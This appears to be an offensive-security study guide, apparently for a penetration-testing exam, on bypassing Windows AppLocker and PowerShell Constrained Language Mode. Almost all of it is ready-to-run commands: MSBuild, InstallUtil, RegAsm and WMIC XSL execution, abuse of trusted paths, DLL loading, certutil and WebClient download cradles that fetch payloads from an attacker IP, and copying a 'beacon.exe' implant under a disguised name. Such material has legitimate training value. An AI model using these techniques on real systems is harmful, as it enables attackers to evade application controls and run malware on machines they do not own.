# AppLocker Bypass — Comprehensive Guide

## What is AppLocker?

AppLocker is a Windows application whitelisting technology that controls which executables, scripts, DLLs, and installers users can run. It uses rules based on publisher, path, or file hash.

**Default rules typically allow:**
- Everything in `C:\Windows\` and `C:\Program Files\`
- Microsoft-signed binaries
- Admin users (often exempt)

**Default rules block:**
- Executables in user-writable locations (`C:\Users\`, `Desktop`, `Downloads`, etc.)
- Unsigned scripts and DLLs
- Custom .exe files

---

## Step 1: Enumerate AppLocker Policy

Before bypassing, understand what's blocked:

```powershell
# Check if AppLocker is running
Get-AppLockerPolicy -Effective | Format-List

# Detailed rules
Get-AppLockerPolicy -Effective -Xml

# Quick check — which rule collections are enforced?
Get-AppLockerPolicy -Effective | Select-Object -ExpandProperty RuleCollections

# Check specific file types
Get-AppLockerPolicy -Effective | Test-AppLockerPolicy -Path C:\Users\Public\test.exe -User Everyone

# Check current language mode (CLM check)
$ExecutionContext.SessionState.LanguageMode
```

```cmd
:: CMD alternative
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\SrpV2
```

---

## Step 2: Choose Your Bypass

### Decision Tree

```
Can you write to C:\Windows\Tasks\ or C:\Windows\Temp\?
├── YES → Copy your .exe there and run it (Trusted Path bypass)
│
└── NO → What's available on the target?
    ├── MSBuild.exe exists?
    │   └── YES → applocker_msbuild.csproj (BEST — no DLL on disk)
    │
    ├── InstallUtil.exe exists?
    │   └── YES → applocker_installutil.cs (compile DLL, run via InstallUtil)
    │
    ├── RegAsm.exe exists?
    │   └── YES → applocker_regasm.cs (compile DLL, run via RegAsm)
    │
    ├── WMIC.exe exists?
    │   └── YES → applocker_wmic.xsl (XSL stylesheet with JScript)
    │
    └── None of the above?
        └── Check for other LOLBins (see full list below)
```

---

## Bypass Technique 1: MSBuild.exe ⭐ RECOMMENDED

**Why it's the best:** No separate compilation needed. MSBuild compiles inline C# in memory. Only a `.csproj` file touches disk.

```cmd
:: Execute (one command, no compilation step)
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe bypass.csproj
```

**File:** `applocker_msbuild.csproj`

**Modes available:** cradle (download PS1), shellcode (AES in-process), command (run cmd)

**Pros:** No DLL on disk, in-memory compilation, bypasses CLM too
**Cons:** Requires .NET 4.0+, .csproj file on disk

---

## Bypass Technique 2: InstallUtil.exe

**How it works:** Loads a .NET DLL and calls its `Uninstall()` method.

```cmd
:: Step 1: Compile DLL (on target or transfer pre-compiled)
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe ^
  /target:library /platform:x64 /unsafe ^
  /out:bypass.dll applocker_installutil.cs

:: Step 2: Execute via InstallUtil
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe ^
  /logfile= /LogToConsole=false /U bypass.dll
```

**File:** `applocker_installutil.cs`

**Key flags:**
- `/U` — calls Uninstall() (where our payload is)
- `/logfile=` — suppresses log file creation
- `/LogToConsole=false` — suppresses console output

**Pros:** Well-documented, reliable, multiple payload modes
**Cons:** Requires DLL on disk, compilation step

---

## Bypass Technique 3: RegAsm.exe / RegSvcs.exe

**How it works:** Registers a .NET assembly as a COM component. Calls `[ComRegisterFunction]` during registration.

```cmd
:: Generate strong name key (required for RegSvcs, optional for RegAsm)
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\sn.exe -k key.snk

:: Compile
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe ^
  /target:library /platform:x64 ^
  /keyfile:key.snk ^
  /out:bypass.dll applocker_regasm.cs

:: Execute via RegAsm (no admin needed with /U)
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\RegAsm.exe /U bypass.dll

:: OR Execute via RegSvcs
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\RegSvcs.exe bypass.dll
```

**File:** `applocker_regasm.cs`

**Pros:** Less commonly monitored than InstallUtil
**Cons:** RegSvcs needs strong name key, DLL on disk

---

## Bypass Technique 4: WMIC XSL

**How it works:** WMIC processes XSL stylesheets that can contain JScript code.

```cmd
:: Local XSL file
wmic os get /format:"C:\Users\Public\bypass.xsl"

:: Remote XSL (downloads from your HTTP server — no file on disk!)
wmic os get /format:"http://192.168.45.175/bypass.xsl"
```

**File:** `applocker_wmic.xsl`

**Pros:** Remote execution possible (no file on target disk), simple
**Cons:** WMIC deprecated/removed in newer Windows, JScript only

---

## Bypass Technique 5: Trusted Path Abuse

AppLocker default rules allow execution from `C:\Windows\` subdirectories. Some subdirectories are **user-writable**:

```cmd
:: Check which subdirectories are writable
icacls C:\Windows\Tasks
icacls C:\Windows\Temp
icacls C:\Windows\Tracing
icacls C:\Windows\Registration\CRMLog
icacls C:\Windows\System32\FxsTmp
icacls C:\Windows\System32\spool\drivers\color
icacls C:\Windows\System32\Tasks
icacls C:\Windows\SysWOW64\Tasks
```

**Common writable paths:**

| Path | Usually Writable? |
|------|------------------|
| `C:\Windows\Tasks` | ✅ Yes |
| `C:\Windows\Temp` | ✅ Yes |
| `C:\Windows\Tracing` | ✅ Yes |
| `C:\Windows\System32\spool\drivers\color` | ✅ Yes |
| `C:\Windows\System32\Tasks` | Sometimes |

```cmd
:: Copy your exe to a trusted path and run it
copy beacon.exe C:\Windows\Tasks\update.exe
C:\Windows\Tasks\update.exe
```

**Pros:** Simplest bypass — just copy and run
**Cons:** May be blocked by hash/publisher rules (not just path rules)

---

## Bypass Technique 6: DLL Hijacking

If AppLocker only blocks executables but NOT DLLs (common — DLL rules have performance impact), you can load a malicious DLL via a legitimate exe:

```cmd
:: Check if DLL rules are enforced
Get-AppLockerPolicy -Effective | Select -ExpandProperty RuleCollections | Where-Object {$_.RuleCollectionType -eq "Dll"}

:: If DLL rules are NOT enforced:
:: 1. Find a legitimate exe in a whitelisted path
:: 2. Place your malicious DLL where the exe expects to find it
:: 3. Run the exe — it loads your DLL

:: Example: rundll32 (always whitelisted)
rundll32.exe bypass.dll,EntryPoint
```

---

## Bypass Technique 7: PowerShell Constrained Language Mode

When AppLocker is active, PowerShell enters CLM. Use our Session 3 CLM bypass:

```cmd
:: Via MSBuild (no DLL needed)
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe clm_bypass.csproj

:: Via InstallUtil
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=false /U clm_bypass.dll
```

**Files:** See `powershell_runners/clm_bypass_msbuild.csproj` and `clm_bypass_installutil.cs`

---

## Quick Reference: LOLBin Paths

All these binaries live in `C:\Windows\Microsoft.NET\Framework64\v4.0.30319\`:

| Binary | Technique | File Needed |
|--------|-----------|-------------|
| `MSBuild.exe` | Inline C# in .csproj | `.csproj` only |
| `InstallUtil.exe` | Load DLL, call Uninstall() | `.dll` |
| `RegAsm.exe` | Register COM, call [ComRegisterFunction] | `.dll` |
| `RegSvcs.exe` | Register COM+, call constructor | `.dll` + `.snk` |
| `csc.exe` | Compile C# on target | `.cs` source |

Other useful LOLBins:

| Binary | Path | Technique |
|--------|------|-----------|
| `WMIC.exe` | `C:\Windows\System32\` | XSL stylesheet |
| `mshta.exe` | `C:\Windows\System32\` | HTA files with VBScript/JScript |
| `rundll32.exe` | `C:\Windows\System32\` | Load arbitrary DLLs |
| `cscript.exe` | `C:\Windows\System32\` | Run .vbs/.js scripts |

---

## Compilation Cheat Sheet

```cmd
:: ── MSBuild (no compilation needed) ──
MSBuild.exe bypass.csproj

:: ── InstallUtil ──
csc.exe /target:library /platform:x64 /unsafe /out:bypass.dll applocker_installutil.cs
InstallUtil.exe /logfile= /LogToConsole=false /U bypass.dll

:: ── InstallUtil with CLM bypass (needs PS automation ref) ──
csc.exe /target:library /platform:x64 ^
  /reference:System.Management.Automation.dll ^
  /out:bypass.dll applocker_installutil.cs
InstallUtil.exe /logfile= /LogToConsole=false /U bypass.dll

:: ── RegAsm ──
sn.exe -k key.snk
csc.exe /target:library /platform:x64 /keyfile:key.snk /out:bypass.dll applocker_regasm.cs
RegAsm.exe /U bypass.dll

:: ── Find csc.exe path ──
dir /s /b C:\Windows\Microsoft.NET\csc.exe

:: ── Find System.Management.Automation.dll ──
powershell -c "[PSObject].Assembly.Location"
```

---

## Exam Workflow: AppLocker + CLM Scenario

```
1. Land on target (e.g., via macro)
2. Check: $ExecutionContext.SessionState.LanguageMode
   → "ConstrainedLanguage" = CLM active = AppLocker is on
3. Check writable paths: icacls C:\Windows\Tasks
4. Transfer bypass file:
   - certutil -urlcache -f http://192.168.45.175/bypass.csproj C:\Windows\Tasks\b.csproj
   - OR: powershell (New-Object Net.WebClient).DownloadFile('http://192.168.45.175/bypass.csproj','C:\Windows\Tasks\b.csproj')
5. Execute:
   C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe C:\Windows\Tasks\b.csproj
6. Beacon calls back → Profit
```

---

## Troubleshooting

| Problem | Cause | Fix |
|---------|-------|-----|
| "Access denied" on MSBuild | Wrong .NET path | Try Framework (32-bit) instead of Framework64 |
| "Assembly not found" on InstallUtil | Missing reference | Add full path to System.Management.Automation.dll |
| csc.exe not found | .NET not in PATH | Use full path: `C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe` |
| RegSvcs "strong name required" | No .snk file | Generate with `sn.exe -k key.snk` then recompile |
| WMIC "not recognized" | Windows 11 23H2+ | WMIC removed — use MSBuild or InstallUtil instead |
| Payload runs but no callback | Architecture mismatch | Match shellcode arch to .NET framework (x64 vs x86) |
| "This program is blocked" | Hash-based rule | Use a different LOLBin or modify the binary slightly |
